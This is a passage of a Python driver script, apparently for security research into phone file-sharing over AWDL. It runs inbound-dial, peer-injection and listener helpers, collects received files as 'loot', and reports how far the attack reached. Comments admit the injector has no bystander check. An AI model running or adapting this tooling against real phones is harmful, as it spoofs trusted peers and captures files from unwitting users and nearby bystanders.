                    say("    AWDL diagnostics, taken before the first dial:")
                    say_probe(["ip", "-6", "addr", "show", "dev", "awdl0"],
                              timeout=20)
                    say_probe(["ip", "-6", "route", "show", "dev", "awdl0"],
                              timeout=20)
                    neigh_probe(host, "awdl0")
                if not args.host and shutil.which("nc"):
                    rc_nc, _ = say_probe(["nc", "-6", "-vz", "-w", "3",
                                          scoped_link_local(host, "awdl0"),
                                          str(port)], timeout=12)
                    if rc_nc != 0:
                        say("    the TCP pre-probe has already failed, so the dial "
                            "below is expected to fail too. It is made anyway: the "
                            "probe and the dial take different code paths, and a "
                            "disagreement between them would itself be a finding.")

                cmd = [sys.executable, INBOUND, "--host", host,
                       "--iface", "awdl0", "--port", str(port),
                       "--name", args.name, "--file", payload,
                       "--connect-retries", "1",
                       "--timeout", "%.1f" % args.connect_timeout]
                if args.discover_first:
                    cmd.append("--discover-first")
                say(f"    $ {' '.join(cmd)}")
                DIALLED.append((host, str(port)))
                try:
                    p = subprocess.run(cmd, capture_output=True, text=True,
                                       timeout=args.inbound_timeout)
                    out_now, rcode = p.stdout + p.stderr, p.returncode
                except subprocess.TimeoutExpired as exc:
                    # Never let this escape. The only except clause around this
                    # block catches KeyboardInterrupt, so before this change a
                    # slow child sent the reason for the failure to stderr and
                    # it never reached the transcript that gets zipped and sent.
                    out_now = _as_text(exc.stdout) + _as_text(exc.stderr)
                    out_now += ("\n[run.py] inbound_ask.py ran past %.0f s and was "
                                "killed." % args.inbound_timeout)
                    rcode = 124
                for l in out_now.splitlines():
                    say("    " + l)
                mark_inbound_rungs(out_now)
                say(f"    round {attempt} ended {time.time() - read_at:.0f} s "
                    f"after the address was read")

                if rcode == 0 or 8 in reached:
                    break
                if attempt < rounds:
                    say("    no TLS. Re-reading the phone's address and port "
                        "before the next round, because dialling the same "
                        "snapshot again would not be a retry.")

            if no_door:
                say(f"    {no_door}")
                say("")
                say("    This is not a failure of the attack. The phone simply")
                say("    has no door open at the moment. Send it one file from")
                say("    the iPad, accept it, and run this again straight")
                say("    away. The socket stays open for minutes afterwards.")
            elif 8 not in reached:
                say("\n    inbound never reached TLS. The phone as it stands now:")
                latest_ll, latest_ll_how = pixel_link_local()
                latest_port, latest_port_how = pixel_listening_port()
                say("      dialled this run     : "
                    + ", ".join(f"[{h}]:{pt}" for h, pt in DIALLED))
                say(f"      mosey0 link-local now: {latest_ll or latest_ll_how}")
                say(f"      listening port now   : "
                    f"{latest_port or latest_port_how}")
                if latest_ll and DIALLED and latest_ll != DIALLED[-1][0]:
                    say("      the address rotated again during the last round, "
                        "so even that dial finished against an address the phone "
                        "no longer held. That is a fault in our timing. It is NOT "
                        "a result about AWDL or about Mosey and must not be "
                        "written up as one.")
            say("\n    >>> Photograph the phone's screen NOW if a prompt "
                "appeared. The screenshot is the result.")
            return

        # -------------------------------------------------------- full mode
        say("\n[6] FULL: listener up, then the fabricated peer on air.")
        if not gate:
            say("[!] the gate failed, so nothing can reach the listener. "
                "Run --mode inbound instead. Stopping.")
            return

        tmpl = args.template_from
        if not tmpl:
            say("    no --template-from given; the injector will pick the "
                "loudest non-Pixel sender and report it.")

        lst = subprocess.Popen(
            [sys.executable, LISTEN, "--iface", "awdl0",
             "--addr", eui64(OUR_MAC), "--name", args.name,
             "--loot", os.path.join(run, "loot")],
            stdout=open(os.path.join(run, "listener.log"), "w", buffering=1),
            stderr=subprocess.STDOUT)
        children.append(lst)
        time.sleep(3)
        say("    listener started, logging to listener.log")

        cmd = [sys.executable, INJECT, "--iface", args.inject_iface,
               "--our-mac", OUR_MAC, "--duration", str(args.duration),
               "--outdir", os.path.join(run, "out")]
        if tmpl:
            cmd += ["--template-from", tmpl]
        # The claim that used to be printed here, that the injector refuses
        # to transmit when strangers are audible, was not true: no such check
        # exists in inject_service.py. Saying it was a stated containment
        # control that did not exist, which is worse than having none.
        say("    NOTE: the injector does not itself check for bystanders. Only")
        say("    run this in a room you have checked, or run session.py's")
        say("    radio check first and read its roll call.")
        say(f"    $ {' '.join(cmd)}")
        p = subprocess.run(cmd, capture_output=True, text=True,
                           timeout=args.duration + 180)
        for l in (p.stdout + p.stderr).splitlines():
            say("    " + l)

        say("\n    >>> Open Quick Share on the Pixel, pick our device, send a "
            "photo. Then photograph the share sheet and the prompt.")
        say("    Waiting 120s for the transfer.")
        time.sleep(120)

    except KeyboardInterrupt:
        say("\n[!] interrupted by operator")
    finally:
        cleanup()

        # --------------------------------------------------- the rung table
        say("\n" + "=" * 72)
        say("HOW FAR IT GOT")
        say("=" * 72)
        scope = set(MODE_SCOPE.get(args.mode, set(range(1, 14))))
        if args.announce_first:
            scope |= {4}          # rung 4 is the only one that path can mark
        if args.mode == "inbound" and args.discover_first:
            scope |= {9}
        top = 0
        for n, name in RUNGS:
            if n in reached:
                mark, top = "PASS", n
            elif n not in scope:
                mark = " n/a"
            else:
                mark = "  . "
            say(f"  {mark}  {n:2d}  {name}")
        say("")
        say("  n/a means this mode never attempts that rung, so it is not a")
        say("  failure. In gate mode only rung 6 is in scope.")
        say("")
        say("  what this run did establish, whatever the rung says:")
        say(f"    both adapters set up and owl started : "
            f"{'yes' if bringup_ok else ('skipped' if bringup_ok is None else 'NO')}")
        say(f"    active monitor on the data card      : {active_mon}")
        say(f"    the phone's AWDL MAC in its log      : "
            f"{'yes, ' + str(pmac) if phone_found else 'NO'}")
        if DIALLED:
            say("    address(es) we actually dialled      : "
                + ", ".join(f"[{h}]:{pt}" for h, pt in DIALLED))
            say("      (the log line above is what the phone SAID; these are "
                "what its interface was holding when we dialled)")
        say(f"    the phone answered us on that link   : "
            f"{'yes' if 6 in reached else 'no'}")
        say("")
        say(f"  highest rung reached: {top}")
        if top >= 13:
            say("  >>> COMPLETE. A file the user chose to send is on our disk.")
        elif args.mode == "inbound" and top >= 10:
            say("  >>> The phone raised an accept prompt under a name we chose.")
            say("      That is the finding and the photograph is the evidence.")
            say("      Note what it is NOT. Nobody accepted anything unless")
            say("      rung 11 reads PASS, and rung 11 is only ever marked by a")
            say("      200 from /Upload. A 200 from /Ask means the prompt was")
            say("      drawn, nothing more.")
        elif top >= 6:
            say("  >>> Rung %d reached. Whatever stopped it is above that, and "
                "the reason is in %s."
                % (top, "listener.log" if args.mode == "full"
                   else "the transcript above"))
        elif top == 0:
            # Rung 0 is not a result about AWDL. It means the experiment never
            # started, so saying "the data path is the blocker" would be a
            # claim about the protocol drawn from a failure of our own kit.
            # Confusing the two cost an evening early in the radio work.
            if args.mode == "inbound":
                say("  >>> INBOUND CONNECT FAILED BEFORE TLS. No inbound rung was")
                say("      reached, so this run did not test /Ask or /Upload yet.")
                say("      Use the AWDL diagnostics above (host, port, route,")
                say("      neighbour table, TCP pre-probe), then rerun immediately")
                say("      while the phone's listening socket is still open.")
            else:
                say("  >>> NOTHING WAS TESTED. Not one rung was reached, so this")
                say("      says nothing about AirDrop or about Mosey. Something")
                say("      stopped before the first frame went out. The reason is")
                say("      in the transcript above, and it will be one of:")
                say("        * the bring-up script failed (owl missing, or a card")
                say("          that will not do active monitor mode)")
                say("        * only one adapter present, or the wrong one named")
                say("        * the phone's AWDL address was never found")
                say("      Fix that and rerun. Do not report a rung of 0 as a")
                say("      finding, because it is not one.")
        else:
            say("  >>> Stopped at or below the gate, at rung %d. The data path "
                "is the blocker." % top)
            say("      This IS a measurable result: report the rung.")

        z = shutil.make_archive(run, "zip", os.path.dirname(run),
                                os.path.basename(run))
        say(f"\n  zipped: {z}  ({os.path.getsize(z) // 1024} KB)")
        say("  Keep that zip whole. Trimming it discards the transcript.")


if __name__ == "__main__":
    main()
